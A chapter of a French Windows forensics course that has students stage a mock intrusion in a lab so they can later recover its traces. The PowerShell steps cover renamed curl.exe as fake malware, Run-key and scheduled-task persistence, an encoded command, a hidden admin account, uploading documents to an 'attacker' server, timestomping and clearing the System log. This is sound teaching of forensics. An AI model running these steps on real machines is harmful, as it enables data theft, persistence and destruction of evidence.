---
title: Chapitre 5 — Jouer l'attaque
source: Cyber/04 Forensic/Forensic Windows par la pratique.md
note: Forensic Windows par la pratique
up:
- - Forensic Windows par la pratique
  - ../index.md
- - Partie II — Créer les traces, puis les recueillir
  - index.md
---

## 5.1 Un faux programme malveillant

Il nous faut un programme qui laisse les mêmes traces qu'un vrai, sans en avoir les effets. On prend tout simplement `curl.exe`, un outil de Microsoft Windows qui télécharge et envoie des fichiers, et on le renomme `majfacture.exe`. Il est signé, inoffensif, et sait envoyer un document vers une autre machine : exactement ce qu'il faut.

Ce choix n'est pas artificiel. De nombreux attaquants utilisent des programmes légitimes renommés, justement parce qu'un antivirus les laisse passer. Au chapitre 10, on verra que le déguisement se démasque facilement, car le nom d'origine reste inscrit à l'intérieur du fichier.

## 5.2 Le serveur de l'attaquant

La VM `STATION` jouera aussi le rôle du serveur distant. Elle doit pouvoir donner un fichier à télécharger et en recevoir un. Le petit programme Python ci-dessous fait les deux. L'enregistrer sous `C:\Attaquant\recepteur.py`.

```python
from http.server import ThreadingHTTPServer, SimpleHTTPRequestHandler
from pathlib import Path
import sys

RECU = Path("recu")
RECU.mkdir(exist_ok=True)

class Recepteur(SimpleHTTPRequestHandler):
    def do_PUT(self):
        taille = int(self.headers.get("Content-Length", 0))
        nom = Path(self.path).name or "sans_nom"
        (RECU / nom).write_bytes(self.rfile.read(taille))
        self.send_response(201)
        self.end_headers()

adresse = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
ThreadingHTTPServer((adresse, 8080), Recepteur).serve_forever()
```


Ce serveur n'a ni mot de passe ni chiffrement. Il ne doit tourner que sur le réseau interne du laboratoire, et seulement le temps de l'exercice.

Préparer l'archive piégée, puis démarrer le serveur sur l'adresse de la VM `STATION`, que donne la commande `ipconfig`.

```powershell
cd C:\Attaquant
Copy-Item C:\Windows\System32\curl.exe .\majfacture.exe
Compress-Archive .\majfacture.exe .\maj_facturation.zip
python .\recepteur.py ADRESSE_DE_STATION
```


Windows demandera d'autoriser Python dans le pare-feu : accepter pour les réseaux privés.

## 5.3 Tenir le journal de l'attaquant

C'est la clé de tout l'exercice. À chaque étape, on note l'heure UTC et l'action. Ce journal sera le corrigé auquel on comparera ses conclusions. Sur `POSTE-LEA`, connecté avec le compte `lea`, ouvrir une console PowerShell en administrateur et définir cette petite fonction.

```powershell
function Noter($texte) {
    "{0:yyyy-MM-dd HH:mm:ss}Z  {1}" -f (Get-Date).ToUniversalTime(), $texte |
        Add-Content E:\journal-scenario.txt
}
Noter 'Debut du scenario'
```


Laisser au moins une ou deux minutes entre deux étapes. Une attaque jouée en vingt secondes donne une chronologie illisible.

## 5.4 Étape 1 : le téléchargement et le lancement

Cette étape se fait **à la souris**, comme le ferait Léa, car les traces ne sont pas les mêmes qu'en ligne de commande.

1. Dans Edge, ouvrir `http://ADRESSE_DE_STATION:8080/maj_facturation.zip` et accepter le téléchargement, même si le navigateur prévient.
2. Dans l'explorateur, faire un clic droit sur l'archive, « Extraire tout », dans le dossier `Téléchargements`.
3. Double-cliquer sur `majfacture.exe`. Une fenêtre s'ouvre et se referme.
4. Recommencer une deuxième fois, une minute plus tard.

Noter ensuite ces actions dans le journal.

```powershell
Noter 'Telechargement et extraction de maj_facturation.zip par Edge'
Noter 'Deux lancements de majfacture.exe par double-clic'
```


## 5.5 Étape 2 : la reconnaissance

Un attaquant qui arrive sur un poste cherche d'abord à savoir où il est. Il utilise presque toujours les mêmes commandes de Windows. À partir d'ici, tout se tape dans la console administrateur.

```powershell
Noter 'Reconnaissance'
whoami /all
hostname
ipconfig /all
net user
net localgroup
tasklist
```


Prise isolément, chacune de ces commandes est banale. C'est leur succession en moins d'une minute, sur le poste d'une comptable, qui ne l'est pas.

## 5.6 Étape 3 : l'installation et la persistance

On copie le programme dans un dossier discret, puis on s'assure qu'il reviendra, de deux manières différentes.

```powershell
Noter 'Installation dans ProgramData et persistance'
New-Item -ItemType Directory C:\ProgramData\MajFacture | Out-Null
Copy-Item "$env:USERPROFILE\Downloads\maj_facturation\majfacture.exe" C:\ProgramData\MajFacture\

# 1. Au démarrage de la session de Léa
Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name MajFacture `
    -Value 'C:\ProgramData\MajFacture\majfacture.exe --version'

# 2. Par une tâche planifiée, à chaque ouverture de session
$action = New-ScheduledTaskAction -Execute 'C:\ProgramData\MajFacture\majfacture.exe' -Argument '--version'
$quand  = New-ScheduledTaskTrigger -AtLogOn
Register-ScheduledTask -TaskName 'MajFacture' -Action $action -Trigger $quand
```


Selon la langue de Windows et la façon d'extraire, le chemin du dossier `Téléchargements` peut différer ; l'adapter si la copie échoue.

## 5.7 Étape 4 : une commande cachée et un compte de secours

L'attaquant lance ensuite une commande PowerShell encodée. L'encodage n'est pas un chiffrement : il rend seulement le texte illisible au premier regard. Notre commande se contente d'écrire la date dans un fichier.

```powershell
Noter 'PowerShell encode'
$texte = 'Get-Date | Out-File C:\ProgramData\MajFacture\trace.txt'
$code  = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($texte))
powershell.exe -NoProfile -EncodedCommand $code
```


Il crée enfin un compte d'administration pour pouvoir revenir. Le mot de passe est demandé à l'écran, afin de ne pas l'écrire dans l'historique.

```powershell
Noter 'Creation du compte support_lab'
$mdp = Read-Host 'Mot de passe du compte de test' -AsSecureString
New-LocalUser -Name support_lab -Password $mdp -Description 'Support'
Add-LocalGroupMember -SID 'S-1-5-32-544' -Member support_lab
```


Le groupe est désigné par son SID, car son nom change avec la langue : *Administrators* en anglais, *Administrateurs* en français.

## 5.8 Étape 5 : le vol des documents

Ouvrir d'abord à la souris le dossier `Contrats`, puis double-cliquer sur `contrat_alpha.txt` et `tarifs_2026.txt`. L'attaquant regarde ce qu'il va prendre. Puis, dans la console :

```powershell
Noter 'Ouverture de deux documents, puis archive et envoi'
$docs = "$env:USERPROFILE\Documents\Contrats"
Compress-Archive $docs C:\ProgramData\MajFacture\envoi.zip
C:\ProgramData\MajFacture\majfacture.exe -T C:\ProgramData\MajFacture\envoi.zip `
    http://ADRESSE_DE_STATION:8080/envoi.zip
```


Sur `STATION`, le fichier doit apparaître dans `C:\Attaquant\recu`. Le vol a eu lieu.

## 5.9 Étape 6 : l'effacement des traces

Il reste à faire le ménage, comme le ferait un attaquant pressé.

```powershell
Noter 'Nettoyage'
# Vieillir le programme de sept ans
$f = Get-Item C:\ProgramData\MajFacture\majfacture.exe
$f.CreationTime = '2019-01-01 08:00:00'
$f.LastWriteTime = '2019-01-01 08:00:00'

# Supprimer l'archive envoyée
Remove-Item C:\ProgramData\MajFacture\envoi.zip

# Effacer le journal System
wevtutil cl System
Noter 'Fin du scenario'
```


Terminer à la souris : envoyer à la corbeille l'archive `maj_facturation.zip` restée dans les téléchargements.

On a choisi d'effacer le journal `System` et non `Security`, pour garder de la matière. Le chapitre 16 propose de recommencer en effaçant les deux, ce qui est plus réaliste et nettement plus difficile.

> **Ne pas éteindre la machine.** Une partie des traces ne se trouve encore qu'en mémoire. Passer directement au chapitre 6. Si l'on doit s'arrêter, enregistrer l'état de la VM (« suspendre » ou « enregistrer ») plutôt que de l'éteindre.

## 5.10 Le scénario en un coup d'œil

```mermaid
flowchart TB
    A["1. Téléchargement et lancement<br/>par Léa"] --> B["2. Reconnaissance<br/>whoami, ipconfig, net"]
    B --> C["3. Installation<br/>clé Run et tâche planifiée"]
    C --> D["4. PowerShell encodé<br/>et compte support_lab"]
    D --> E["5. Archive des contrats<br/>et envoi"]
    E --> F["6. Dates falsifiées, suppressions,<br/>journal System effacé"]
```


## 5.11 À retenir

- Un programme légitime renommé laisse les mêmes traces qu'un vrai logiciel malveillant.
- Le journal du scénario est le corrigé ; sans lui, on ne peut pas mesurer ses erreurs.
- Les actions à la souris et les actions en ligne de commande ne laissent pas les mêmes artefacts.

---
